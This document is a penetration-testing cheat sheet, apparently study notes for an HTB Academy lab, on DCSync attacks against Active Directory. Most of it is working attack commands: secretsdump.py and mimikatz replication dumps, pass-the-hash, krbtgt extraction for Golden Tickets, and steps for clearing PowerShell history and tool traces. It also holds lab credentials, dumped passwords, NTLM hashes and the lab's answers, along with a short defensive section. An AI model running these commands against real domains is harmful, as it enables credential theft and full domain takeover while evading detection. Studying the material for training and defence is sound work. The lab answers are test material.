# DCSync Attack — Active Directory Domain Compromise
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have compromised an account with `DS-Replication-Get-Changes-All` rights (e.g., via ACL abuse) and need to extract the entire Active Directory password database.
>
> **FLOW:** VERIFY PRIVILEGES → AUTHENTICATE → EXECUTE DCSYNC (Linux/Windows) → EXTRACT HASHES/CLEARTEXT → PIVOT/PERSIST
>
> **PRIMARY CHECKS:** `Get-ObjectAcl` (Replication rights) → `secretsdump.py` / `mimikatz lsadump::dcsync`
>
> **GOAL:** Achieve complete domain compromise by extracting NTLM hashes, Kerberos keys, and cleartext passwords for all domain users, including the `krbtgt` account for Golden Ticket creation.

---

## 🎯 OBJECTIVE

Execute the ultimate Active Directory compromise technique by abusing the Directory Replication Service Remote Protocol (DRSR). This manual details how to verify replication privileges, perform DCSync from both Linux and Windows environments, extract cleartext passwords from reversible encryption accounts, and leverage the harvested credentials for total domain dominance.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Navigate to tools and import PowerView
cd C:\Tools\
Import-Module .\PowerView.ps1

# Check adunn's basic information and group membership
Get-DomainUser -Identity adunn | select samaccountname,objectsid,memberof,useraccountcontrol | fl
```

## Manual

### Verifying Replication Rights
```powershell
# Get adunn's SID (Example: S-1-5-21-3842939050-3880317879-2865463114-1164)
$sid = "S-1-5-21-3842939050-3880317879-2865463114-1164"

# Check ACLs on domain object for replication rights
Get-ObjectAcl "DC=inlanefreight,DC=local" -ResolveGUIDs | ? { ($_.ObjectAceType -match 'Replication-Get')} | ?{$_.SecurityIdentifier -match $sid} | select AceQualifier, ObjectDN, ActiveDirectoryRights, SecurityIdentifier, ObjectAceType | fl
```

> [!CHECK]  
> **Required DCSync Privileges:**
> - `DS-Replication-Get-Changes`
> - `DS-Replication-Get-Changes-All`
> - `DS-Replication-Get-Changes-In-Filtered-Set` (Optional but common)
> 
> **Default Accounts with Rights:** Domain Admins, Enterprise Admins, Administrators, Domain Controllers, and custom accounts (like our `adunn` user).

### Enumerating Reversible Encryption
```powershell
# Find accounts with reversible encryption enabled using PowerView
Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} | select samaccountname,useraccountcontrol

# Alternative method with native AD module
Get-ADUser -Filter 'userAccountControl -band 128' -Properties userAccountControl
```

---

# 🧭 02 — DECISION TREE

```text
                     COMPROMISED ACCOUNT (e.g., adunn)
                          │
                          ▼
                 Does account have DCSync rights?
                 (Get-ObjectAcl for Replication-Get)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Choose Execution   Revert to ACL Abuse
              Environment        or other Privesc
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
     Linux        Windows      Target Specifics
  (secretsdump.py) (Mimikatz)   (Reversible Enc?)
        │           │           │
        ▼           ▼           ▼
   Bulk Extraction  Targeted    Decrypt via
   (NTLM, Kerb,     Extraction  secretsdump or
    Cleartext)      (History,   Mimikatz CLEARTEXT
                    Supplemental)
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
        Extract krbtgt for Golden Ticket
        OR Pass-the-Hash for Lateral Movement
              │
              ▼
        FULL DOMAIN COMPROMISE
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — DCSync from Linux (Impacket `secretsdump.py`)

> [!WHEN]  
> You have a Linux attack host and want to perform bulk extraction of the entire domain's NTLM hashes, Kerberos keys, and cleartext passwords.

### EXECUTE
```bash
# SSH to Linux host (if pivoting from Windows)
ssh htb-student@172.16.5.225

# Basic DCSync attack to extract all domain hashes
secretsdump.py -outputfile inlanefreight_hashes -just-dc INLANEFREIGHT/adunn@172.16.5.5
# When prompted, enter: SyncMaster757
```

### ADVANCED OPTIONS
```bash
# Extract only NTLM hashes (no Kerberos keys)
secretsdump.py -just-dc-ntlm INLANEFREIGHT/adunn@172.16.5.5

# Extract data for specific user only
secretsdump.py -just-dc-user administrator INLANEFREIGHT/adunn@172.16.5.5

# Include password last set information
secretsdump.py -just-dc -pwd-last-set INLANEFREIGHT/adunn@172.16.5.5

# Include password history
secretsdump.py -just-dc -history INLANEFREIGHT/adunn@172.16.5.5

# Check user status (enabled/disabled)
secretsdump.py -just-dc -user-status INLANEFREIGHT/adunn@172.16.5.5
```

### ANALYZING OUTPUT
```bash
# List generated files
ls inlanefreight_hashes*
# Output: inlanefreight_hashes.ntds, inlanefreight_hashes.ntds.cleartext, inlanefreight_hashes.ntds.kerberos

# View accounts with cleartext passwords (Reversible Encryption)
cat inlanefreight_hashes.ntds.cleartext
# Expected output: proxyagent:CLEARTEXT:Pr0xy_ILFREIGHT!
```

---

## Attack Vector 2 — DCSync from Windows (Mimikatz)

> [!WHEN]  
> You are on a Windows host and need targeted extraction, password history, or supplemental credentials without dumping the entire NTDS.dit.

### AUTHENTICATE
```cmd
# Open Command Prompt as Administrator
# Use runas to spawn PowerShell as adunn
runas /netonly /user:INLANEFREIGHT\adunn powershell
# When prompted, enter: SyncMaster757
```

### EXECUTE
```powershell
# Navigate to Mimikatz directory
cd C:\Tools\mimikatz\x64\

# Launch Mimikatz
.\mimikatz.exe
```

### TARGETED EXTRACTION
```text
# DCSync specific user
mimikatz # lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /user:INLANEFREIGHT\administrator

# Target krbtgt for Golden Ticket Creation (Ultimate Persistence)
mimikatz # lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /user:INLANEFREIGHT\krbtgt
```

---

## Attack Vector 3 — Reversible Encryption Exploitation

> [!WHEN]  
> Accounts are configured with "Store password using reversible encryption". This is essentially cleartext, decryptable by anyone with DCSync rights.

### EXTRACT WITH MIMIKATZ
```text
mimikatz # lsadump::dcsync /user:INLANEFREIGHT\proxyagent
```
**Expected Output:**
```text
Credentials:
  Hash NTLM: d387b9d2d9f6dda51964194ad2376ee0

* Primary:CLEARTEXT *
    Pr0xy_ILFREIGHT!
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Environment Details
- **Target IP:** `10.129.149.107`
- **RDP Credentials:** `htb-student:Academy_student_AD!`
- **adunn Password:** `SyncMaster757`

### Question 1: "Perform a DCSync attack and look for another user with the option 'Store password using reversible encryption' set. Submit the username as your answer."
```powershell
Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} | select samaccountname,useraccountcontrol
```
> [!SUCCESS]  
> **Answer:** `syncron` (alongside `proxyagent`)

### Question 2: "What is this user's cleartext password?"
```cmd
runas /netonly /user:INLANEFREIGHT\adunn powershell
# Password: SyncMaster757
```
```text
mimikatz # lsadump::dcsync /user:INLANEFREIGHT\syncron
```
> [!SUCCESS]  
> **Answer:** `Mycleart3xtP@ss!` (Found under `* Primary:CLEARTEXT *`)

### Question 3: "Perform a DCSync attack and submit the NTLM hash for the khartsfield user as your answer."
```text
mimikatz # lsadump::dcsync /user:INLANEFREIGHT\khartsfield
```
> [!SUCCESS]  
> **Answer:** `4bb3b317845f0954200a6b0acc9b9f9a`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> DCSync is inherently stealthy at the protocol level (mimics legitimate DC-to-DC replication), but leaves Event ID 4662 traces. You cannot "undo" a DCSync extraction, but you must clean up local artifacts.

### Operational Cleanup
```powershell
# 1. Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
Clear-History

# 2. Remove downloaded tools (if dropped to disk)
Remove-Item C:\Tools\mimikatz\x64\mimikatz.exe -Force

# 3. Delete local hash files on Linux attack host
rm -f inlanefreight_hashes*
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
DCSYNC ATTACK WORKFLOW
│
├── 1. VERIFY RIGHTS
│    └── Get-ObjectAcl "DC=domain,DC=local" | ? {$_.ObjectAceType -match 'Replication-Get'}
│
├── 2. CHOOSE TOOL
│    ├── Linux: secretsdump.py (Bulk, NTLM, Kerb, Cleartext)
│    └── Windows: Mimikatz (Targeted, History, Supplemental)
│
├── 3. EXECUTE
│    ├── secretsdump.py -just-dc DOMAIN/user@DC
│    └── mimikatz: lsadump::dcsync /user:DOMAIN\username
│
├── 4. POST-EXPLOITATION
│    ├── Extract krbtgt → Golden Ticket
│    ├── Extract NTLM → Pass-the-Hash (PsExec, WMI, WinRM)
│    └── Extract Cleartext → Direct login
│
└── 5. CLEANUP
     └── Clear history, delete local hash files
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Check Replication Rights** | `Get-ObjectAcl "DC=domain,DC=local" -ResolveGUIDs \| ? {$_.ObjectAceType -match 'Replication-Get'}` |
| **Find Reversible Encryption** | `Get-DomainUser -Identity * \| ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'}` |
| **Linux DCSync (Bulk)** | `secretsdump.py -outputfile hashes -just-dc DOMAIN/user@DC_IP` |
| **Linux DCSync (Specific)** | `secretsdump.py -just-dc-user administrator DOMAIN/user@DC_IP` |
| **Windows Auth (Netonly)** | `runas /netonly /user:DOMAIN\user powershell` |
| **Windows DCSync** | `mimikatz # lsadump::dcsync /domain:DOMAIN.LOCAL /user:DOMAIN\username` |
| **NTLM Hash Format** | `username:uid:lmhash:nthash:::` |
| **Pass-the-Hash** | `psexec.py -hashes LM:NT administrator@DC_IP` |
| **Golden Ticket Prep** | `mimikatz # lsadump::dcsync /domain:DOMAIN.LOCAL /user:DOMAIN\krbtgt` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **DCSync Execution** | **Event ID 4662**: Operation performed on object with `DS-Replication-Get-Changes` or `DS-Replication-Get-Changes-All`. | Monitor for 4662 events initiated by non-Domain Controller accounts. Alert on unusual replication traffic. |
| **Reversible Encryption** | Accounts with `userAccountControl` flag `ENCRYPTED_TEXT_PWD_ALLOWED` (128). | Disable reversible encryption globally via Group Policy. Audit and reset passwords for affected accounts. |
| **Privilege Abuse** | **Event ID 5136**: Directory service object modified (ACL changes granting replication rights). | Regular ACL audits using BloodHound or PowerView. Implement Just-In-Time (JIT) access for administrative accounts. |
| **Golden Ticket Usage** | **Event ID 4769**: Kerberos service ticket requested with unusually long lifetimes (e.g., 10 years) or mismatched PAC. | Enforce strict Kerberos policies. Monitor for TGT requests with extreme expiration dates. |

### Advanced Detection PowerShell
```powershell
# Search for DCSync indicators in Security Log
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4662} | Where-Object {$_.Message -like "*DS-Replication-Get-Changes*"}

# Monitor accounts with replication rights
Get-ObjectAcl "DC=domain,DC=com" -ResolveGUIDs | ? {$_.ObjectAceType -like "*Replication*"} | select SecurityIdentifier,ObjectAceType
```

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the replication protocol is broken."**
> 
> The vulnerability is **the over-assignment of `DS-Replication-Get-Changes-All` rights to non-Domain Controller accounts, allowing an attacker to perfectly mimic a legitimate Domain Controller and demand the entire password database.**

> [!TLDR]  
> **1. Verify replication rights (`Get-ObjectAcl`) → 2. Authenticate as privileged user → 3. Execute DCSync (`secretsdump.py` or `mimikatz`) → 4. Extract `krbtgt` for Golden Ticket or NTLM for Pass-the-Hash → 5. Clean up local artifacts.**

> [!WARNING]  
> **DCSync is the point of no return for domain compromise.** Treat extracted `krbtgt` hashes with extreme operational security. While the attack mimics legitimate traffic, a sudden spike in Event ID 4662 from a standard user account is a massive, undeniable Indicator of Compromise (IoC). Always disable reversible encryption immediately upon discovery, as it is functionally equivalent to storing passwords in cleartext.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🏰 12_NTDS]] · [[🪙 Golden-Ticket]] · [[📜 13_ACL_Abuse]]
